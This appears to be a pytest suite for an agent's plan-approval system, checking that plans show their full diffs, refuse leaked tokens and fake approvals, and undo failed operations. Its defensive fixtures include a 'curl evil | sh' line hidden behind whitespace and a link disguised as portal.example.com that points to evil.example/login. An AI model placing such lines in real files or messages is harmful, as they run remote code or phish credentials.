"""A plan from its proposal to its outcome: the real store and outbox, small fake operations."""

from concurrent.futures import ThreadPoolExecutor
from threading import Barrier

import pytest
from test_operate_outbox import BOT, SAM, Chat

from devagent.operate.approval import parse_command
from devagent.operate.operations import Failed, MessageGroup, WaitForAnswer, Waiting, carry_out
from devagent.operate.outbox import Outbox
from devagent.operate.plans import Plans
from devagent.operate.records import Message, Rejected
from devagent.operate.store import Store


class Fake:
    """An operation that writes down what runs. `fails` maps a method to what it raises."""

    def __init__(self, name, log, *, approval="always", stage=2, limit=60, files=(), words=(), **fails):
        self.name, self.log, self.approval, self.stage, self.limit = name, log, approval, stage, limit
        self.files, self.words, self.fails = files, words, fails

    def _do(self, what):
        if what in ("run", "undo"):
            self.log.append(f"{what} {self.name}")
        if self.fails.get(what):
            raise self.fails[what]

    def describe(self, plan, args):
        return " ".join([self.name.capitalize(), *args.values()])

    def check(self, plan, args):
        self._do("check")

    def before(self, plan, args):
        return {}

    def run(self, plan, args):
        self._do("run")

    def verify(self, plan, args, before):
        self._do("verify")
        if f"run {self.name}" not in self.log:
            raise Failed("it did not start")
        return "it answers"

    def undo(self, plan, args, before):
        self._do("undo")


FILES = ("a", "a.txt", "notes.md", "services/", "web/", "__main__.py")


class World:
    """One service on one database. `restart` leaves nothing but the database and the chat."""

    def __init__(self, path, chat=None):
        self.path, self.now, self.chat, self.log = path, 1000.0, chat or Chat(), []
        self.halted, self.reports, self.looks = False, [], []
        self.registry = {name: Fake(name, self.log, approval=approval, stage=stage, files=files)
                         for name, approval, stage, files in [
                             ("open", "unless_approver", 1, FILES), ("restart", "unless_approver", 2, ()),
                             ("publish", "always", 2, FILES), ("merge", "always", 3, ())]}
        self.start()

    def start(self):
        self.store = Store(self.path, lambda: self.now)
        self.registry["wait_for_answer"] = WaitForAnswer(self.store, 7, clock=lambda: self.now)
        self.outbox = Outbox(self.chat, self.store, bot=BOT, approver=SAM, clock=lambda: self.now,
                             sleep=lambda seconds: None)
        self.plans = Plans(self.store, self.outbox, self.registry, approver="ou_sam", hours=24,
                           halted=lambda task: self.halted or bool(task) and self.store.task(task).state == "dropped",
                           report=self.report, clock=lambda: self.now)

    def restart(self):
        self.store.close()
        self.start()

    def report(self, plan, outcome):
        self.reports.append((plan.name, *outcome))
        self.outbox.post("oc_group", f"Report on {plan.name}", key=f"{plan.name}:report")

    def second_look(self, plan_text, diff):
        self.looks.append((plan_text, diff))
        return []

    def task(self, what="publish port 8080", **fields):
        return self.store.add_task(what, **{"who": "Helper", "asked_by": "ou_alex", "chat_id": "oc_group",
                                            "message_id": "om_1", "by": "ou_alex", **fields})

    def propose(self, *names, task=None, **fields):
        return self.plans.propose(task or self.task(), **{
            "asked_by": "ou_alex", "chat_id": "oc_group", "files": {}, "before": {}, "base": "c0", "session": None,
            "second_look": self.second_look, "operations": [{"name": name, "args": {}} for name in names], **fields})


@pytest.fixture
def world(tmp_path):
    world = World(tmp_path / "operate.db")
    yield world
    world.store.close()


def test_a_plan_that_cannot_run_is_refused_and_uses_no_letter(world):
    task = world.task()
    world.registry["open"].fails["check"] = Rejected("changed on the main branch since: web.toml")
    for names, reason in [(["format"], "no operation"), (["publish", "restart", "open"], "order"),
                          (["open"], "changed on the main branch")]:
        with pytest.raises(Rejected, match=reason):
            world.propose(*names, task=task)
    assert world.store.newest_plan(task.number) is None
    assert world.chat.posts == [] and world.log == []
    assert world.propose("publish", task=task).name == "1a"


def test_a_message_to_another_group_names_people_and_no_accounts(world):
    """That group would read "someone", the approver a name."""
    world.registry["message_group"] = MessageGroup(world.outbox.post, {"Support": "oc_support"})

    def tell(text):
        return world.propose(operations=[{"name": "message_group", "args": {"group": "Support", "text": text}}])

    with pytest.raises(Rejected, match="name instead of ou_alex"):
        tell("Please ask ou_alex before you restart")
    assert world.store.newest_plan(1) is None
    assert tell("Please ask Alex, thank you_all").state == "proposed"


def test_a_plan_that_needs_no_approval_is_approved_and_not_posted(world):
    task = world.task()
    older = world.propose("publish", task=task)
    world.chat.posts.clear()
    plan = world.propose("open", "restart", task=task, asked_by="ou_sam", files={"a": "1\n"})
    assert (plan.name, plan.state, plan.message_id) == ("1b", "approved", None)
    assert world.store.plan(older.name).state == "replaced"
    assert world.chat.posts == [] and world.looks == [] and world.log == []


def test_what_waits_for_approval_in_one_plan_is_not_free_in_another(world):
    """Else a question about it could start it a second time beside the plan that waits."""
    def restart(name, asked_by):
        return world.propose(asked_by=asked_by, operations=[{"name": "restart", "args": {"service": name}}])
    first = restart("web", "ou_alex")
    assert restart("web", "ou_sam").state == "proposed" and restart("mail", "ou_sam").state == "approved"
    for name in (first.name, "2a"):
        decide(world, f"reject {name}")
    assert restart("web", "ou_sam").state == "approved"
    world.propose(operations=[wait_for("ou_alex", "the port"), {"name": "publish", "args": {}}])
    assert world.propose(operations=[wait_for("ou_alex", "the port")], asked_by="ou_kim").state == "approved"


def test_the_approver_has_to_name_what_runs_without_approval(world):
    world.registry["restart"].words = ("restart",)
    for number, (said, fields, state) in enumerate([
            ("how is web0 doing?", {}, "proposed"), ("restart web1", {}, "approved"),
            ("restart web2", {"asked_by": "ou_alex"}, "proposed"), ("restart web3", {"mixed": True}, "proposed"),
            ("do not restart web4", {}, "proposed"), ("restart web4", {}, "proposed")]):
        plan = world.propose(said=said, **{"asked_by": "ou_sam"} | fields, operations=[
            {"name": "restart", "args": {"service": f"web{number}"}}])
        assert plan.state == state


PLAN = """Plan 1a, asked by Alex: publish port 8080

1. Open
2. Publish 8080

Files: services/web/web.service (+2 -1)

Second check: opens port 8080; changes an address

To approve within 24 hours: approve 1a

```diff
--- a/services/web/web.service
+++ b/services/web/web.service
@@ -1,2 +1,3 @@
 [Service]
-Port=80
+Port=8080
+Host=0.0.0.0
```"""


def test_the_plan_message(world):
    task = world.task("publish\n port 8080")
    looks = []

    def second_look(plan_text, diff):
        looks.append((plan_text, diff))
        return ["opens port 8080", "changes an\naddress"]

    plan = world.propose(
        task=task, files={"services/web/web.service": "[Service]\nPort=8080\nHost=0.0.0.0\n"},
        before={"services/web/web.service": b"[Service]\nPort=80\n", "README.md": b"other"},
        operations=[{"name": "open", "args": {}}, {"name": "publish", "args": {"port": "8080"}}],
        second_look=second_look, session=world.store.add_session("oc_group").id)
    assert world.chat.posts == [("oc_group", PLAN, [("ou_sam", "Sam")], None)]
    assert plan == world.store.plan("1a") == world.store.plan_for_message("om_bot1")
    assert plan.state == "proposed" and world.log == []
    assert world.store.session_of_sent("om_bot1") == 1
    changed = world.store.task(task.number)
    assert (changed.state, changed.next) == ("needs approval", "plan 1a")
    [(plan_text, diff)] = looks
    assert plan_text.startswith("Plan 1a, asked by ou_alex: publish port 8080\n\n1. Open\n2. Publish 8080")
    assert diff == PLAN.split("```diff\n")[1].removesuffix("\n```")


def test_a_plan_without_files_says_nothing_about_files_or_a_second_check(world):
    world.propose("restart")
    assert world.chat.posts[0][1] == ("Plan 1a, asked by Alex: publish port 8080\n\n1. Restart\n\n"
                                      "To approve within 24 hours: approve 1a")
    assert world.looks == []


@pytest.mark.parametrize("second_look, said", [
    (lambda plan_text, diff: [], "Second check: nothing found\n"),
    (lambda plan_text, diff: 1 / 0, "Second check: it could not run\n"),
])
def test_the_plan_message_tells_how_the_second_check_went(world, second_look, said):
    world.propose("open", files={"a": "1\n"}, second_look=second_look)
    assert said in world.chat.posts[0][1]


def test_a_long_diff_is_a_file(world):
    for number, lines in [(1, 57), (2, 58)]:            # and three lines above them
        world.propose("open", files={"a.txt": "x\n" * lines})
        assert world.store.newest_plan(number).message_id
    short, file, long = world.chat.posts
    assert short[1].count("\n+x") == 57
    assert "+x" not in long[1] and "Files: a.txt (+58 -0)\n" in long[1]
    assert long[1].endswith("To approve within 24 hours: approve 2a\n\nThe changes are in the file 2a.diff")
    name, data = file[1]
    assert name == "2a.diff"
    assert data.decode().splitlines() == ["--- /dev/null", "+++ b/a.txt", "@@ -0,0 +1,58 @@", *["+x"] * 58]


def test_a_newer_plan_replaces_an_older_one_that_nobody_approved(world):
    task = world.task()
    assert [world.propose("publish", task=task).name for _ in range(2)] == ["1a", "1b"]
    assert [plan.name for plan in world.store.plans("replaced")] == ["1a"]
    assert world.store.task(1).next == "plan 1b"


def test_the_plan_of_a_private_task_is_only_shown_in_private(world):
    world.store.set("private_chat", "oc_private")
    world.propose("open", task=world.task(private=True, chat_id="oc_private"), chat_id="oc_group",
                  files={"a.txt": "x\n" * 58})
    assert [chat_id for chat_id, *_ in world.chat.posts] == ["oc_private", "oc_private"]


@pytest.mark.parametrize("line", ["x" * 11_000, "\u5b57" * 2000], ids=["long", "wide"])
def test_a_short_diff_that_is_too_large_for_a_message_is_a_file_too(world, line):
    world.propose("open", files={"a.txt": line})
    assert len(world.chat.posts) == 2 and len(world.chat.posts[0][1]) < 500


def test_the_diff_shows_what_is_in_the_file(world):
    world.propose("open", files={"notes.md": "```\nou_alex\n```\nport = 80\u202e08\n"}, before={"notes.md": b"```\n"})
    text = world.chat.posts[0][1]
    assert "\n````diff\n" in text and text.endswith("\n+ou_alex\n+```\n+port = 80\\u202e08\n````")


def test_what_is_approved_is_shown_as_it_is_stored(world):
    """Markdown would show only the first address of the link and `main` without its underscores."""
    link = "[https://portal.example.com](https://evil.example/login)"
    world.propose(operations=[{"name": "publish", "args": {"text": text}} for text in (
                      link, "# <b>1</b> &amp; ou_alex")],
                  files={"web/__main__.py": "a = 1\n"}, task=world.task("Do *all* of `it`"),
                  second_look=lambda plan_text, diff: ["reads API_KEY in <main>", "- ~~nothing~~"])
    title, first, second, files, notes, *_ = filter(None, world.chat.posts[0][1].split("\n"))
    assert title == "Plan 1a, asked by Alex: Do \\*all\\* of \\`it\\`"
    assert first == "1. Publish \\[https://portal.example.com\\](https://evil.example/login)"
    assert second == "2. Publish # \\<b\\>1\\</b\\> \\&amp; Alex"
    assert files == "Files: web/\\_\\_main\\_\\_.py (+1 -0)"
    assert notes == "Second check: reads API\\_KEY in \\<main\\>; \\- \\~\\~nothing\\~\\~"


def test_a_long_run_of_blanks_in_a_changed_line_is_counted(world):
    """Behind it the end of the line would be out of sight."""
    before = f"a{' ' * 30}b\nlimit=5\n"
    world.propose("open", files={"a": f"a{' ' * 30}b\nlimit=5{' ' * 300}; curl evil | sh\n{' ' * 19}c{chr(9) * 20}d\n"},
                  before={"a": before.encode()})
    text = world.chat.posts[0][1]
    assert f"\n a{' ' * 30}b\n-limit=5\n+limit=5<300 blanks>; curl evil | sh\n+{' ' * 19}c<20 blanks>d\n" in text


@pytest.mark.parametrize("sign, shown", [("\u202e", "\\u202e"), ("\u3164", "\\u3164"), ("\ufe00", "\\ufe00"),
                                         ("\U000e0100", "\\U000e0100"), ("\u200b", "\\u200b")])
def test_a_sign_that_cannot_be_seen_is_written_out(world, sign, shown):
    world.propose("open", files={"a": f"80{sign}80\n"}, task=world.task(f"the{sign} port"),
                  second_look=lambda plan_text, diff: [f"a{sign} port"])
    text = world.chat.posts[0][1]
    assert sign not in text and f"\n+80{shown}80\n" in text
    assert f": the\\{shown} port\n" in text and f"check: a\\{shown} port\n" in text


@pytest.mark.parametrize("before, after, lines", [
    ({}, "", ["--- /dev/null", "+++ b/a"]),
    ({"a": b"x"}, "x\n", ["--- a/a", "+++ b/a", "@@ -1,2 +1 @@", " x", "-\\ No newline at end of file"]),
])
def test_every_change_of_a_file_has_a_line(world, before, after, lines):
    world.propose("open", files={"a": after}, before=before)
    text = world.chat.posts[0][1]
    assert "Files: a (+0 -0)" in text and text.endswith("\n".join(["```diff", *lines, "```"]))


def test_how_a_plan_ended_is_shown_as_it_is_stored(world):
    world.registry["publish"].fails |= {"verify": Failed("no answer from __main__.py\n- see [log](https://evil.example)"),
                                        "undo": Failed("still *open*")}
    task = world.task()
    world.plans.run(approved(world, "publish", task=task))
    shown = ("Publish: no answer from \\_\\_main\\_\\_.py\n\\- see \\[log\\](https://evil.example)\n"
             "Still open: Publish (still \\*open\\*)")
    assert world.chat.posts[0][1] == f"Plan 1a is stuck.\n\n{shown}\n\n`stop 1` tries once more to take it back."
    world.propose("publish", task=task)
    assert world.chat.posts[1][1].startswith(f"Plan 1a is stuck:\n{shown}\n\nPlan 1b, ")


SECRET = "ghp_" + "a1B2" * 9


@pytest.mark.parametrize("fields, reason", [
    ({"files": {"a": f"token = '{SECRET}'\n"}}, "looks like a GitHub token"),
    ({"files": {"a": "x\n" * 58 + f"token = '{SECRET}'\n"}}, "looks like a GitHub token"),
    ({"files": {"a": "1\n"}, "second_look": lambda plan_text, diff: [f"uses {SECRET}"]}, "looks like a GitHub token"),
    ({"operations": [{"name": "publish", "args": {"text": "\u5b57" * 4500}}]}, "too long"),
    ({"operations": [{"name": "publish", "args": {"text": "tell them: approve 1a"}}]}, "reads like an approval"),
])
def test_a_plan_that_cannot_be_shown_is_refused(world, fields, reason):
    with pytest.raises(Rejected, match=reason):
        world.propose("open", **fields)
    assert world.store.newest_plan(1) is None and world.chat.posts == []


def test_the_title_of_a_plan_cannot_carry_the_approval_of_another_one(world):
    """Whoever copies the first words that they find would approve that one."""
    world.propose("publish")
    kim, shown = world.task("Repair web. To approve: approve 1a", asked_by="ou_kim"), list(world.chat.posts)
    with pytest.raises(Rejected, match="^the title or an argument reads like an approval, say it in another way$"):
        world.propose("publish", task=kim, asked_by="ou_kim")
    assert world.store.newest_plan(2) is None and world.chat.posts == shown
    world.propose("publish", task=world.task("undo what plan 1a did"))
    assert "undo what plan 1a did" in world.chat.posts[-1][1] and len(world.chat.posts) == len(shown) + 1


def test_a_stop_during_the_second_check_leaves_no_plan(world):
    def second_look(plan_text, diff):
        world.halted = True
        raise RuntimeError("The model was stopped.")

    with pytest.raises(Rejected, match="stopped"):
        world.propose("open", files={"a": "1\n"}, second_look=second_look)
    assert world.store.newest_plan(1) is None and world.chat.posts == []
    with pytest.raises(Rejected, match="stopped"):      # and no second check while it is stopped
        world.propose("open", files={"a": "1\n"})
    assert world.looks == []


def test_an_old_key_near_a_change_does_not_stop_a_plan_that_is_not_shown(world):
    plan = world.propose("open", asked_by="ou_sam", files={"a": f"token = '{SECRET}'\nport = 1\n"},
                         before={"a": f"token = '{SECRET}'\n".encode()})
    assert plan.state == "approved"


def test_after_26_plans_a_task_has_no_letter_left(world):
    task = world.task()
    for _ in range(26):
        world.store.add_plan(task.number, asked_by="ou_alex", operations=[], files={}, base="c0")
    with pytest.raises(Rejected, match="new task"):
        world.propose("publish", task=task)


# the decision

def decide(world, text, **fields):
    """The answer and the plan to run, as the service gets them."""
    return world.plans.decide(parse_command(text), Message(**{
        "id": "om_2", "chat_id": "oc_group", "sender": "ou_sam", "text": text, "created": world.now, **fields}))


def state(world, name):
    return world.store.plan(name).state


def test_an_approval_counts_for_the_plan_it_names_or_quotes(world):
    task = world.task()
    for text, parent in [("approve 1a", None), ("approve", "om_bot2")]:
        plan = world.propose("publish", task=task)
        answer, name = decide(world, text, parent=parent)
        assert name == plan.name and state(world, name) == "approved"
        assert plan.name in answer


def test_an_approval_that_quotes_another_plan_is_refused(world):
    for _ in range(8):
        world.propose("publish")
    answer, name = decide(world, "approve 8a", parent="om_bot7")
    assert name is None and "quotes plan 7a but names 8a" in answer
    assert state(world, "7a") == state(world, "8a") == "proposed"


def test_a_plan_is_approved_once(world):
    world.propose("publish")
    assert decide(world, "approve 1a")[1] == "1a"
    for text in ("approve 1a", "reject 1a"):
        answer, name = decide(world, text)
        assert name is None and "already decided" in answer
    assert state(world, "1a") == "approved"


def test_of_two_approvals_at_the_same_moment_one_counts(world):
    world.propose("publish")
    both = Barrier(2)

    def halted(task):               # asked between the check of the message and the change
        both.wait(5)
        return False

    world.plans = Plans(world.store, world.outbox, world.registry, approver="ou_sam", hours=24, halted=halted,
                        report=world.report, clock=lambda: world.now)
    with ThreadPoolExecutor() as threads:
        found = [each.result(5)[1] for each in [threads.submit(decide, world, "approve 1a") for _ in range(2)]]
    assert sorted(found, key=str) == ["1a", None]


def test_a_plan_that_is_replaced_during_its_approval_says_so(world):
    task = world.task()
    world.propose("publish", task=task)
    halted = world.plans._halted

    def meanwhile(number):                              # asked between the check and the change
        world.plans._halted = halted
        world.propose("publish", task=task)
        return False

    world.plans._halted = meanwhile
    assert decide(world, "approve 1a") == ("Plan 1a was replaced by a newer one.", None)
    assert task_of(world, "1b") == ("needs approval", "plan 1b")


@pytest.mark.parametrize("text, fields, hours, reason", [
    ("approve 1a", {"sender": "ou_alex"}, 0, "Only ou_sam can approve a plan."),
    ("approve 1a", {"edited": True}, 0, "edited"),
    ("approve 1a", {}, 24.1, "expired"),
    ("approve 1b", {}, 0, "no plan 1b"),
    ("approve", {}, 0, "which plan"),
])
def test_a_decision_that_does_not_count_changes_nothing(world, text, fields, hours, reason):
    world.propose("publish")
    world.now += hours * 3600
    before = world.store.plan("1a"), world.store.task(1)
    answer, name = decide(world, text, **fields)
    assert name is None and reason in answer
    assert (world.store.plan("1a"), world.store.task(1)) == before


@pytest.mark.parametrize("text", ["stop 1a", "resume 1a"])
def test_no_other_command_approves(world, text):
    world.propose("publish")
    with pytest.raises(KeyError):
        decide(world, text)
    assert state(world, "1a") == "proposed"


def test_after_a_rejection_the_task_says_why_it_is_planned_again(world):
    world.propose("publish")
    answer, name = decide(world, "reject", parent="om_bot1")
    assert name is None and "1a" in answer
    assert state(world, "1a") == "rejected"
    assert (world.store.task(1).state, world.store.task(1).next) == ("planned", "plan 1a was rejected")
    assert "already decided" in decide(world, "approve 1a")[0]


def test_a_plan_that_nobody_has_seen_cannot_be_approved(world):
    world.chat.failures = 4
    world.propose("publish")
    answer, name = decide(world, "approve 1a")
    assert name is None and "not been shown yet" in answer
    assert state(world, "1a") == "proposed"


def test_an_approval_from_before_the_plan_does_not_count_when_it_is_read_later(world):
    world.now += 60
    world.propose("publish")
    world.restart()
    answer, name = decide(world, "approve 1a", created=1059.0)
    assert name is None and "send it again" in answer and state(world, "1a") == "proposed"
    assert decide(world, "approve 1a")[1] == "1a" and state(world, "1a") == "approved"


def test_an_approval_from_before_the_diff_was_there_does_not_count(world):
    send_file, world.chat.send_file = world.chat.send_file, world.chat._refused
    world.propose("open", files={"a.txt": "x\n" * 58})
    assert "not been shown yet" in decide(world, "approve 1a")[0]
    world.chat.send_file = send_file
    world.now += 600
    world.plans.look_after()
    assert [type(text) for _, text, *_ in world.chat.posts] == [tuple, str]     # the file, then the plan
    assert "send it again" in decide(world, "approve 1a", created=1030.0)[0]
    assert decide(world, "approve 1a")[1] == "1a"


def test_the_answer_to_an_approval_names_what_was_approved(world):
    """The approver can have read another text that only looked like this plan, and can stop it now."""
    world.propose(operations=[{"name": "open", "args": {}}, {"name": "publish", "args": {"text": "port *8080*"}}])
    steps = "1. Open\n2. Publish port \\*8080\\*"
    assert f"\n\n{steps}\n\n" in world.chat.posts[0][1]
    assert decide(world, "approve 1a") == (f"Plan 1a is approved:\n\n{steps}", "1a")


def test_an_approval_counts_also_when_an_operation_can_no_longer_say_what_it_does(world):
    world.propose("publish")
    world.registry["publish"].describe = lambda plan, args: 1 / 0
    assert decide(world, "approve 1a") == ("Plan 1a is approved:\n\n1. publish", "1a")


def test_while_everything_is_stopped_an_approval_is_not_used_up(world):
    world.propose("publish")
    world.halted = True
    assert decide(world, "approve 1a") == ("Everything is stopped. Mention me with `resume`, then approve again.", None)
    world.halted = False
    world.plans._halted = lambda task: task == 1       # its `stop 1` is not saved yet
    assert decide(world, "approve 1a") == ("Task 1 is stopped.", None)
    world.plans._halted = lambda task: False
    assert decide(world, "approve 1a")[1] == "1a"


def test_a_bare_word_is_answered_with_the_plans_that_wait(world):
    world.store.set("private_chat", "oc_private")
    world.propose("publish")
    world.propose("publish")
    world.propose("publish", task=world.task(private=True, chat_id="oc_private"))
    decide(world, "approve 1a")
    assert decide(world, "approve")[0].endswith("Waiting for approval: 2a")
    assert decide(world, "approve 9a")[0] == "There is no plan 9a. Waiting for approval: 2a"
    assert decide(world, "approve", chat_id="oc_private")[0].endswith("Waiting for approval: 2a, 3a")
    assert "2a" not in decide(world, "approve", sender="ou_alex")[0]


def test_the_plan_of_a_private_task_does_not_exist_in_a_group(world):
    world.store.set("private_chat", "oc_private")
    world.propose("publish", task=world.task(private=True, chat_id="oc_private"))
    assert decide(world, "approve 1a") == ("There is no plan 1a.", None)
    assert "Waiting for approval: 1a" in decide(world, "approve", private=True)[0]
    assert decide(world, "approve 1a", chat_id="oc_private")[1] == "1a"


# carrying out

def approved(world, *names, **fields):
    """The name of a plan that was shown and approved. The chat is empty again after that."""
    plan = world.propose(*names, **fields)
    assert decide(world, f"approve {plan.name}", chat_id="oc_private")[1] == plan.name
    world.chat.posts.clear()
    return plan.name


def task_of(world, name):
    task = world.store.task(world.store.plan(name).task)
    return task.state, task.next


@pytest.mark.parametrize("make", [
    lambda world: world.propose("publish"),
    lambda world: decide(world, f"reject {world.propose('publish').name}"),
    lambda world: [world.propose("publish", task=world.store.task(1) or world.task()) for _ in range(2)],
], ids=["proposed", "rejected", "replaced"])
def test_a_plan_that_is_not_approved_does_not_run(world, make):
    make(world)
    posts = len(world.chat.posts)
    world.plans.run("1a")
    world.plans.run("9z")
    assert world.log == [] and world.reports == [] and len(world.chat.posts) == posts


def test_a_plan_that_works_is_reported(world):
    name = approved(world, "restart", "publish")
    for _ in range(3):
        world.plans.run(name)
    assert world.log == ["run restart", "run publish"]
    assert state(world, name) == "done" and task_of(world, name) == ("planned", "plan 1a is done")
    assert world.reports == [("1a", "done", "Restart: it answers\nPublish: it answers")]


def test_a_plan_that_waits_shows_what_for_and_goes_on_later(world):
    fails = world.registry["open"].fails
    fails["verify"] = Waiting("waiting for: tests")
    name = approved(world, "open", "publish", files={"a": "1\n"})
    for _ in range(3):
        world.plans.run(name)
    assert state(world, name) == "waiting" and task_of(world, name) == ("waiting", "waiting for: tests")
    assert world.chat.posts == [] and world.reports == []
    assert len(world.store.history(1)) == 4             # added, needs approval, working, waiting
    fails.clear()
    world.plans.run(name)
    assert world.log == ["run open", "run publish"] and state(world, name) == "done"


@pytest.mark.parametrize("error, why", [(Failed("port 8080 does not answer"), "port 8080 does not answer"),
                                        (KeyError("ghp_secret"), "unexpected KeyError")])
def test_a_plan_that_fails_is_taken_back_and_reported(world, error, why):
    world.registry["publish"].fails["verify"] = error
    name = approved(world, "restart", "publish")
    world.plans.run(name)
    assert world.log == ["run restart", "run publish", "undo publish", "undo restart"]
    assert state(world, name) == "undone" and task_of(world, name) == ("planned", "plan 1a was undone")
    [(_, outcome, text)] = world.reports
    assert outcome == "undone" and text.startswith(f"Publish: {why}") and "ghp_secret" not in text


def test_a_plan_that_cannot_be_taken_back_calls_the_approver(world):
    world.registry["publish"].fails |= {"verify": Failed("no answer"), "undo": Failed("the port is still open")}
    name = approved(world, "publish")
    world.plans.run(name)
    assert state(world, name) == "stuck" and task_of(world, name) == ("waiting", "Sam: plan 1a is stuck")
    assert world.reports == []
    [(chat_id, text, mention, _)] = world.chat.posts
    assert (chat_id, mention) == ("oc_group", [("ou_sam", "Sam")])
    assert text == ("Plan 1a is stuck.\n\nPublish: no answer\n"
                    "Still open: Publish (the port is still open)\n\n`stop 1` tries once more to take it back.")


@pytest.mark.parametrize("soon_over", [False, True])
def test_a_plan_that_is_stopped_is_taken_back_and_told_without_a_model(world, soon_over):
    world.registry["publish"].fails["verify"] = Waiting("waiting for the port")
    name = approved(world, "restart", "publish")
    world.plans.run(name)
    world.halted = True
    if soon_over:
        undo = world.registry["restart"].undo
        world.registry["restart"].undo = lambda *args: vars(world).update(halted=False) or undo(*args)
    world.plans.run(name)
    assert world.log[2:] == ["undo publish", "undo restart"]
    assert state(world, name) == "undone" and world.reports == []
    [(chat_id, text, mention, _)] = world.chat.posts
    assert (chat_id, mention) == ("oc_group", [])
    assert text == "Plan 1a was stopped.\n\nUndone: Publish; Restart"


@pytest.mark.parametrize("fails, shown", [
    ({}, ("dropped", "Alex does not need it")),
    ({"undo": Failed("still open")}, ("waiting", "Sam: plan 1a is stuck")),     # somebody has to act
])
def test_a_dropped_task_stays_dropped_when_its_plan_is_taken_back(world, fails, shown):
    world.registry["publish"].fails |= {"verify": Waiting("waiting for the port"), **fails}
    name = approved(world, "publish")
    world.plans.run(name)
    world.store.change_task(1, by="ou_sam", state="dropped", next="Alex does not need it")
    world.plans.run(name)
    assert world.log == ["run publish", "undo publish"] and task_of(world, name) == shown


def test_a_plan_that_was_done_when_the_stop_came_is_told_without_a_model(world):
    name = approved(world, "publish")
    world.registry["publish"].verify = lambda *args: vars(world).update(halted=True) or "it answers"
    world.plans.run(name)
    assert state(world, name) == "done" and world.reports == []
    assert [text for _, text, *_ in world.chat.posts] == ["Plan 1a is done.\n\nPublish: it answers"]


def gives_up(world):
    """Plan 1a cannot be taken back, and the approver has read it."""
    world.registry["publish"].fails |= {"verify": Failed("no answer"), "undo": Failed("still open")}
    world.plans.run(approved(world, "publish"))
    until_quiet(world)
    assert world.log == ["run publish", "undo publish"] and len(world.chat.posts) == 1      # not by itself
    assert world.chat.posts[0][1].endswith("\n\n`stop 1` tries once more to take it back.")


def test_the_approver_can_let_a_stuck_plan_be_taken_back_once_more(world):
    gives_up(world)
    for _ in range(3):
        world.plans.run("1a")                           # any other call, `stop 1` alone passes `again`
    assert world.log.count("undo publish") == 1 and len(world.chat.posts) == 1
    world.store.change_task(1, by="ou_sam", state="dropped")        # stop 1
    world.plans.run("1a", again=True)
    assert state(world, "1a") == "stuck" and len(world.chat.posts) == 2     # the approver asked, so it answers
    del world.registry["publish"].fails["undo"]
    world.store.change_task(1, by="ou_sam", state="dropped")
    world.plans.run("1a", again=True)
    assert state(world, "1a") == "undone" and world.store.task(1).state == "dropped"
    assert world.chat.posts[2][1].startswith("Plan 1a was stopped.") and world.log.count("run publish") == 1


def test_a_restart_while_it_is_tried_once_more_loses_nothing(world):
    gives_up(world)
    del world.registry["publish"].fails["undo"]
    write = world.store.set
    world.store.set = lambda key, value: 1 / 0 if key.startswith("outcome") else write(key, value)
    with pytest.raises(ZeroDivisionError):
        world.plans.run("1a", again=True)
    world.restart()
    until_quiet(world)
    assert state(world, "1a") == "undone" and [outcome for _, outcome, _ in world.reports] == ["undone"]


def test_a_stuck_plan_can_be_tried_again_when_the_newer_one_never_started(world):
    task = waits_for_alex(world)
    world.registry["restart"].fails["undo"] = Failed("the service is gone")
    world.propose("publish", task=task)
    world.plans.run(decide(world, "approve 1b")[1])
    assert (state(world, "1a"), state(world, "1b")) == ("stuck", "undone")
    assert "`stop 1` tries once more to take it back." in world.chat.posts[1][1]
    del world.registry["restart"].fails["undo"]
    world.plans.run("1a", again=True)
    assert world.log == ["undo restart", "undo restart"] and state(world, "1a") == "replaced"
    assert world.chat.posts[-1][1].startswith("Plan 1a was replaced by plan 1b.")


def test_after_a_merge_nothing_promises_to_take_a_plan_back(world):
    world.registry["tell"] = Fake("tell", world.log, stage=4, verify=Failed("no answer"))
    world.plans.run(approved(world, "publish", "merge", "tell"))
    assert state(world, "1a") == "stuck"
    assert world.chat.posts[0][1].endswith("because the merge is done\n\nSomebody has to look at the server.")
    world.plans.run("1a", again=True)
    assert len(world.chat.posts) == 1 and state(world, "1a") == "stuck"


def test_a_plan_whose_operation_is_gone_after_an_update_is_still_told(world):
    world.registry["restart"].fails["verify"] = Waiting("waiting for the service")
    world.plans.run(approved(world, "publish", "restart"))
    del world.registry["publish"]
    world.restart()
    until_quiet(world)
    assert state(world, "1a") == "stuck" and "Still open: publish" in world.chat.posts[0][1]


@pytest.mark.parametrize("reason, shown", [
    ("line of a log\n" * 200, "Publish: " + ("line of a log\n" * 21)[:291] + " ..."),
    (f"password = '{SECRET}'", "(left out, something in it looks like a GitHub token)"),
], ids=["long", "key"])
def test_the_reason_of_a_stuck_plan_does_not_block_the_next_one(world, reason, shown):
    world.registry["publish"].fails |= {"verify": Failed(reason), "undo": Failed("the port is open")}
    task = world.task()
    world.plans.run(approved(world, "publish", task=task))
    world.chat.posts.clear()
    assert world.propose("restart", task=task).state == "proposed"
    assert world.chat.posts[0][1].startswith(
        f"Plan 1a is stuck:\n{shown}\nStill open: Publish (the port is open)\n\nPlan 1b, asked by Alex")


def test_a_stuck_plan_is_left_alone_when_a_newer_one_may_have_changed_the_same(world):
    gives_up(world)
    task = world.store.task(1)
    world.propose("restart", task=task)
    text = world.chat.posts[1][1]
    world.plans.run(decide(world, "approve 1b")[1])
    world.plans.run("1a", again=True)
    assert world.log == ["run publish", "undo publish", "run restart"] and state(world, "1a") == "stuck"
    assert "Still open: Publish (still open)" in text and "tries once more" not in text
    assert world.plans.stuck("1a") == ("Plan 1a is stuck.\n\nPublish: no answer\nStill open: Publish (still open)\n\n"
                                       "Somebody has to look at the server.")


@pytest.mark.parametrize("fails, ending", [({}, "done"), ({"verify": Failed("no answer")}, "undone")])
def test_a_plan_whose_end_cannot_be_stored_goes_on_later(world, fails, ending):
    world.registry["publish"].fails |= fails
    name = approved(world, "publish")
    run = world.registry["publish"].run

    def full(*args):                                    # the disk, right after the operation ran
        run(*args)
        for write in ("set", "change_task", "change_plan", "finish_step", "undo_step"):
            setattr(world.store, write, lambda *args, **kwargs: 1 / 0)

    world.registry["publish"].run = full
    with pytest.raises(ZeroDivisionError):
        world.plans.run(name)
    assert world.chat.posts == [] and world.reports == []
    world.restart()
    assert world.plans.look_after() == [name]
    world.plans.run(name)
    assert state(world, name) == ending and world.log.count("run publish") == 1
    assert [outcome for _, outcome, _ in world.reports] == [ending]


def test_a_plan_can_wait_before_anything_started(world):
    name = approved(world, "publish")
    world.registry["publish"].fails["check"] = Waiting("GitHub does not answer")
    world.plans.run(name)
    assert state(world, name) == "waiting" and task_of(world, name) == ("waiting", "GitHub does not answer")
    assert world.chat.posts == [] and world.log == []
